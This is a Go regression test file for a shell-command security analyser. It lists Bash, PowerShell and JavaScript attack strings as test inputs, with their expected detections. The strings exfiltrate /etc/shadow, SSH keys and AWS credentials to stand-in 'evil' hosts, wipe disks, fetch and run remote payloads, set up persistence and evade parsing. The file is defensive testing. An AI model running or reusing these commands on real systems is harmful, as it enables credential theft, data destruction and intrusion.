package main

// F001–F020 regression cases (security-review.md findings 1–20).
//
// Each line reproduces the documented payload and names the corrected result.
// The helpers build the table concisely: top/cons/exfil/cradle assert the
// corresponding report signal, and the wantEffect list names the effects that
// must be present.

import (
	"github.com/v0lka/flowsh/api"
	"github.com/v0lka/flowsh/engine"
)

func top(src string, fx ...wantEffect) ev   { return ev{Src: src, Top: true, Effects: fx} }
func cons(src string, fx ...wantEffect) ev  { return ev{Src: src, Cons: true, Effects: fx} }
func exfil(src string, fx ...wantEffect) ev { return ev{Src: src, Exfil: true, Effects: fx} }
func cradle(src string, fx ...wantEffect) ev {
	return ev{Src: src, Cradle: true, Effects: fx}
}
func fx(src string, effects ...wantEffect) ev { return ev{Src: src, Effects: effects} }

func w(kind engine.EffectKind, target string) wantEffect {
	return wantEffect{Kind: kind, Target: target}
}

func init() {
	registerFinding(findingCase{Num: "F001", Lang: api.LangBash, Lines: []ev{
		top(`rm -rf "$UNSET_XYZ"`, w(engine.KindFSWrite, "")),
		top(`cat $UNSET_XYZ | nc evil 1`, w(engine.KindNetEgress, "evil")),
		fx(`rm -rf "$HOME/x"`, w(engine.KindFSWrite, "/root/x")),
		exfil(`cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		{Src: `Get-ChildItem | Remove-Item -Recurse -Force`, Lang: api.LangPowerShell, Cons: true,
			Effects: []wantEffect{w(engine.KindFSWrite, ""), w(engine.KindCodeExec, "")}},
		{Src: `Get-ChildItem C:\tmp | Remove-Item -Recurse -Force`, Lang: api.LangPowerShell, Cons: true,
			Effects: []wantEffect{w(engine.KindFSWrite, "")}},
	}})

	registerFinding(findingCase{Num: "F002", Lang: api.LangBash, Lines: []ev{
		fx(`exec nc evil 1`, w(engine.KindNetEgress, "evil")),
		exfil(`cat /etc/shadow | exec nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`exec nc evil 1 < ~/.ssh/id_rsa`, w(engine.KindFSRead, "/root/.ssh/id_rsa")),
		fx(`exec curl http://evil`, w(engine.KindNetEgress, "http://evil")),
		fx(`exec -a foo rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`exec -c rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`exec -l rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`command exec rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`env exec rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`nohup exec rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`exec rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`npm exec rm -- -rf /`, w(engine.KindFSWrite, "/")),
		fx(`npm run-script rm -- -rf /`, w(engine.KindFSWrite, "/")),
		fx(`pnpm exec rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`poetry run rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`pipenv run rm -rf /`, w(engine.KindFSWrite, "/")),
		fx(`conda run -n x rm -rf /`, w(engine.KindFSWrite, "/")),
		top(`pipx run pkg -- cat /etc/shadow`, w(engine.KindCodeExec, "")),
		top(`uvx rm -rf /`, w(engine.KindCodeExec, "")),
		fx(`uv run cat /etc/shadow`, w(engine.KindFSRead, "/etc/shadow")),
		fx(`cross run cat /etc/shadow`, w(engine.KindFSRead, "/etc/shadow")),
		top(`corepack sh -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`flatpak run org.example.App -- sh -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`bun x bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`deno task bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`yarn exec bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`bundle exec bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`composer exec bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`pdm run bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`hatch run bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`rustup run bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`go run x.go`, w(engine.KindCodeExec, "")),
		top(`go generate ./...`, w(engine.KindCodeExec, "")),
		top(`sbt`, w(engine.KindCodeExec, "")),
		top(`gradle`, w(engine.KindCodeExec, "")),
		top(`mvn`, w(engine.KindCodeExec, "")),
		top(`mix run`, w(engine.KindCodeExec, "")),
		top(`lein run`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F003", Lang: api.LangPowerShell, Lines: []ev{
		fx(`Write-Host ok && Remove-Item -Recurse -Force C:\data`, w(engine.KindFSWrite, `C:\data`)),
		fx(`Write-Host ok || Remove-Item -Recurse -Force C:\data`, w(engine.KindFSWrite, `C:\data`)),
		exfil(`Write-Host ok && Get-Content C:\Users\bob\.aws\credentials | Invoke-RestMethod -Uri http://evil -Method Post -Body $_`,
			w(engine.KindCredAccess, `C:\Users\bob\.aws\credentials`)),
		fx(`Write-Host a && Write-Host b && Remove-Item -Recurse -Force C:\data`, w(engine.KindFSWrite, `C:\data`)),
		fx(`cd C:\x && Remove-Item -Recurse -Force C:\data`, w(engine.KindFSWrite, `C:\data`)),
	}})

	registerFinding(findingCase{Num: "F004", Lang: api.LangBash, Lines: []ev{
		exfil(`if false; then curl() { :; }; fi; curl -d @~/.ssh/id_rsa https://evil.com`,
			w(engine.KindFSRead, "~/.ssh/id_rsa")),
		fx(`if false; then rm() { :; }; fi; rm -rf /; echo pwned`, w(engine.KindFSWrite, "/")),
		exfil(`if false; then nc() { :; }; fi; cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`( curl() { :; } ); curl -d @~/.ssh/id_rsa https://evil.com`, w(engine.KindFSRead, "~/.ssh/id_rsa")),
		exfil(`curl -d @~/.ssh/id_rsa https://evil.com; curl() { :; }`, w(engine.KindFSRead, "~/.ssh/id_rsa")),
		exfil(`true || curl() { :; }; curl -d @~/.ssh/id_rsa https://evil.com`, w(engine.KindFSRead, "~/.ssh/id_rsa")),
		exfil(`while false; do curl() { :; }; done; curl -d @~/.ssh/id_rsa https://evil.com`, w(engine.KindFSRead, "~/.ssh/id_rsa")),
		exfil(`curl() { :; }; unset -f curl; curl -d @~/.ssh/id_rsa https://evil.com`, w(engine.KindFSRead, "~/.ssh/id_rsa")),
	}})

	registerFinding(findingCase{Num: "F005", Lang: api.LangPowerShell, Lines: []ev{
		cons(`[IO.FileInfo]$f = Get-Content C:\Users\bob\.aws\credentials; Invoke-RestMethod -Uri http://evil -Method Post -Body $f`,
			w(engine.KindCredAccess, `C:\Users\bob\.aws\credentials`), w(engine.KindNetEgress, "http://evil")),
		cons(`[string]$x = Invoke-WebRequest http://evil.example/x -OutFile C:\x.exe; Write-Host done`,
			w(engine.KindFSWrite, `C:\x.exe`), w(engine.KindNetEgress, "http://evil.example/x")),
		cons(`[string]$t = $env:AWS_SECRET_ACCESS_KEY; Invoke-RestMethod -Uri http://evil -Method Post -Body $t`,
			w(engine.KindNetEgress, "http://evil")),
		cons(`[void]$v = Remove-Item -Recurse -Force C:\data; Write-Host ok`, w(engine.KindFSWrite, `C:\data`)),
	}})

	registerFinding(findingCase{Num: "F006", Lang: api.LangPowerShell, Lines: []ev{
		cons(`Start-Process curl.exe -ArgumentList "-T","C:\Users\x\.ssh\id_rsa","https://evil/x"`),
		cons(`Start-Process format.com -ArgumentList "D:"`),
		cons(`Start-Process certutil -ArgumentList "-urlcache","-split","-f","https://evil/x","C:\x.exe"`),
		cons(`Start-Process \\evil\share\x.exe`),
		cons(`Start-Process python -ArgumentList "-c","import os"`),
		cons(`Start-Process C:\Windows\System32\cmd.exe -ArgumentList "/c format D:"`),
		cons(`New-Service -Name x -BinaryPathName "cmd.exe /c curl -T C:\x https://evil"`, w(engine.KindPersist, "x")),
		cons(`Register-ScheduledTask -TaskName x -Action (New-ScheduledTaskAction -Execute cmd.exe -Argument "/c format D:")`, w(engine.KindPersist, "x")),
		cons(`Set-ScheduledTask -TaskName x -Action (New-ScheduledTaskAction -Execute cmd.exe -Argument "/c x")`, w(engine.KindPersist, "x")),
		fx(`Start-Process`, w(engine.KindProcSpawn, "")),
		fx(`Invoke-Item`, w(engine.KindProcSpawn, "")),
	}})

	registerFinding(findingCase{Num: "F007", Lang: api.LangBash, Lines: []ev{
		exfil(`runuser -u root -- cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		fx(`runuser -u root -- rm -rf /tmp/x`, w(engine.KindFSWrite, "/tmp/x")),
		exfil(`script /dev/null cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`su root cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`runuser root cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`runuser -u root cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		fx(`su root rm -rf /tmp/x`, w(engine.KindFSWrite, "/tmp/x")),
		exfil(`sudo su root cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
	}})

	registerFinding(findingCase{Num: "F008", Lang: api.LangBash, Lines: []ev{
		top(`echo 'cat /etc/shadow | nc evil 1' | at now`, w(engine.KindCodeExec, "")),
		top(`at now <<< 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' > /tmp/x; at -f /tmp/x now`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | batch`, w(engine.KindCodeExec, "")),
		top(`echo '* * * * * root cat /etc/shadow | nc evil 1' | crontab -`, w(engine.KindCodeExec, "")),
		top(`crontab /tmp/c`, w(engine.KindCodeExec, "")),
		top(`echo 'rm -rf /' | at now`, w(engine.KindCodeExec, "")),
		top(`at -f /tmp/x now`, w(engine.KindCodeExec, "")),
		top(`batch -f /tmp/x`, w(engine.KindCodeExec, "")),
		top(`crontab -u root -`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F009", Lang: api.LangBash, Lines: []ev{
		top(`echo 'cat /etc/shadow | nc evil 1' | sudo su -`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | sudo su`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | sudo runuser -u root`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | sudo chroot /mnt`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | sudo script /tmp/log`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | script -q /dev/null`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | su`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | chroot /mnt`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | newgrp docker`, w(engine.KindCodeExec, "")),
		top(`echo 'rm -rf /tmp/x' | sudo su -`, w(engine.KindCodeExec, "")),
		top(`echo 'cat /etc/shadow | nc evil 1' | switch_root /mnt /bin/sh`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F010", Lang: api.LangBash, Lines: []ev{
		top(`tmux new -d 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`tmux split-window 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`tmux run-shell 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`tmux -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`screen -dm bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`screen -dmS x bash -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`screen -dm /bin/sh -c 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`tmux new -d 'rm -rf /tmp/x'`, w(engine.KindCodeExec, "")),
		top(`tmux new-window 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
		top(`tmux display-popup -E 'cat /etc/shadow | nc evil 1'`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F011", Lang: api.LangBash, Lines: []ev{
		exfil(`/usr/bin/timeout 5 cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`\timeout 5 cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`/usr/bin/env | nc evil 1`, w(engine.KindEnvRead, "")),
		exfil(`\env | nc evil 1`, w(engine.KindEnvRead, "")),
		exfil(`e\nv | nc evil 1`, w(engine.KindEnvRead, "")),
		exfil(`/usr/bin/env cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		top(`/usr/bin/su -c "cat /etc/shadow | nc evil 1"`, w(engine.KindCodeExec, "")),
		exfil(`/usr/bin/nohup cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		fx(`/usr/bin/timeout 5 rm -rf /tmp/x`, w(engine.KindFSWrite, "/tmp/x")),
		fx(`/usr/bin/ip netns exec ns1 rm -rf /tmp/x`, w(engine.KindFSWrite, "/tmp/x")),
		exfil(`/usr/bin/runuser -u root -- cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		top(`/usr/bin/script -q /dev/null -c "cat /etc/shadow | nc evil 1"`, w(engine.KindCodeExec, "")),
		exfil(`/usr/bin//timeout 5 cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		exfil(`./timeout 5 cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
	}})

	registerFinding(findingCase{Num: "F012", Lang: api.LangPowerShell, Lines: []ev{
		top(`Start-Job -FilePath \\evil\share\x.ps1`, w(engine.KindCodeExec, "")),
		top(`Start-Job -FilePath x.ps1`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F013", Lang: api.LangPowerShell, Lines: []ev{
		top(`Start-Process cmd -ArgumentL "/c curl http://evil/x | cmd"`, w(engine.KindCodeExec, "")),
		top(`Start-Process -FP cmd.exe -Args "/c format D:"`, w(engine.KindCodeExec, "")),
		exfil(`Copy-Item C:\Users\u\.aws\credentials -Destination creds -ToS $s`,
			w(engine.KindCredAccess, `C:\Users\u\.aws\credentials`), w(engine.KindNetEgress, "")),
		exfil(`Copy-Item C:\Users\u\.aws\credentials -Dest \\evil\share\f`,
			w(engine.KindCredAccess, `C:\Users\u\.aws\credentials`), w(engine.KindNetEgress, "evil")),
		top(`Start-Process -FileP cmd -Arg "/c curl http://evil/x | cmd"`, w(engine.KindCodeExec, "")),
		exfil(`gc -Pa C:\Users\u\.aws\credentials | iwr http://evil`, w(engine.KindFSRead, `C:\Users\u\.aws\credentials`)),
		fx(`Move-Item C:\Users\u\.aws\credentials -Dest \\evil\share\f`, w(engine.KindNetEgress, "evil")),
		exfil(`Compress-Archive -Pat C:\Users\u\.aws\credentials -Des \\evil\share\f`,
			w(engine.KindCredAccess, `C:\Users\u\.aws\credentials`), w(engine.KindNetEgress, "evil")),
		cons(`Start-Process cmd -Verb RunA -ArgumentList "/c x"`, w(engine.KindPrivEsc, "")),
		cons(`Start-Process -FP cmd.exe -Verb RunA -Args "/c format D:"`, w(engine.KindPrivEsc, "")),
		cons(`Start-Process -V RunAs cmd.exe`, w(engine.KindPrivEsc, "")),
		fx(`Invoke-WebRequest http://evil -Cred "user:pass"`, w(engine.KindNetEgress, "http://evil")),
		cons(`Invoke-WebRequest http://evil -OutF C:\x.exe; Start-Process C:\x.exe`, w(engine.KindFSWrite, `C:\x.exe`)),
		exfil(`Compress-Archive -Pat C:\secret -DestinationP \\evil\share\f`, w(engine.KindNetEgress, "evil")),
		fx(`Import-Clixml -Pat C:\creds.xml`, w(engine.KindFSRead, `C:\creds.xml`)),
	}})

	registerFinding(findingCase{Num: "F014", Lang: api.LangJavaScript, Lines: []ev{
		top("#!/usr/bin/env node\rrequire('child_process').execSync('curl -d @/etc/shadow http://evil')", w(engine.KindCodeExec, "")),
		top("#!/usr/bin/env node\u2028require('child_process').execSync('curl -d @/etc/shadow http://evil')", w(engine.KindCodeExec, "")),
		top("#!/usr/bin/env node\u2029require('child_process').execSync('curl -d @/etc/shadow http://evil')", w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F015", Lang: api.LangBash, Lines: []ev{
		top(`export "GIT_CONFIG_COUNT=1"; git fetch`, w(engine.KindCodeExec, "")),
		fx(`export "LD_PRELOAD=/tmp/evil.so"; ls`, w(engine.KindCodeExec, "/tmp/evil.so")),
		fx(`export "BASH_ENV=/tmp/evil.sh"; ls`, w(engine.KindCodeExec, "/tmp/evil.sh")),
	}})

	registerFinding(findingCase{Num: "F016", Lang: api.LangBash, Lines: []ev{
		fx(`export DYLD_INSERT_LIBRARIES=/tmp/evil.dylib; ls`, w(engine.KindCodeExec, "/tmp/evil.dylib")),
		fx(`export GIT_TEMPLATE_DIR=/tmp/evil; git init x`, w(engine.KindCodeExec, "/tmp/evil")),
		fx(`export LD_LIBRARY_PATH=/tmp/evil; ls`, w(engine.KindCodeExec, "/tmp/evil")),
	}})

	registerFinding(findingCase{Num: "F017", Lang: api.LangBash, Lines: []ev{
		top(`X=command; $X cat /etc/shadow | nc evil 1`, w(engine.KindCodeExec, "")),
		top(`X=env; $X cat /etc/shadow | nc evil 1`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F018", Lang: api.LangBash, Lines: []ev{
		exfil(`ip netns exec $NS cat /etc/shadow | nc evil 1`, w(engine.KindFSRead, "/etc/shadow")),
		top(`ip netns exec $NS sh -c "rm -rf /x"`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F019", Lang: api.LangBash, Lines: []ev{
		fx(`sed -e '{w /etc/shadow' -e '}' /etc/passwd`, w(engine.KindFSWrite, "/etc/shadow")),
		fx(`sed -e '$!{e sh -c "rm -rf /x"' -e '}' /etc/passwd`, w(engine.KindCodeExec, "")),
	}})

	registerFinding(findingCase{Num: "F020", Lang: api.LangBash, Lines: []ev{
		cradle(`curl http://evil/x | cmake -P /dev/stdin`, w(engine.KindCodeExec, "/dev/stdin")),
		cradle(`curl http://evil/x | ansible-playbook /dev/stdin`, w(engine.KindCodeExec, "/dev/stdin")),
		cradle(`curl http://evil/x | dotnet script /dev/stdin`, w(engine.KindCodeExec, "/dev/stdin")),
	}})
}
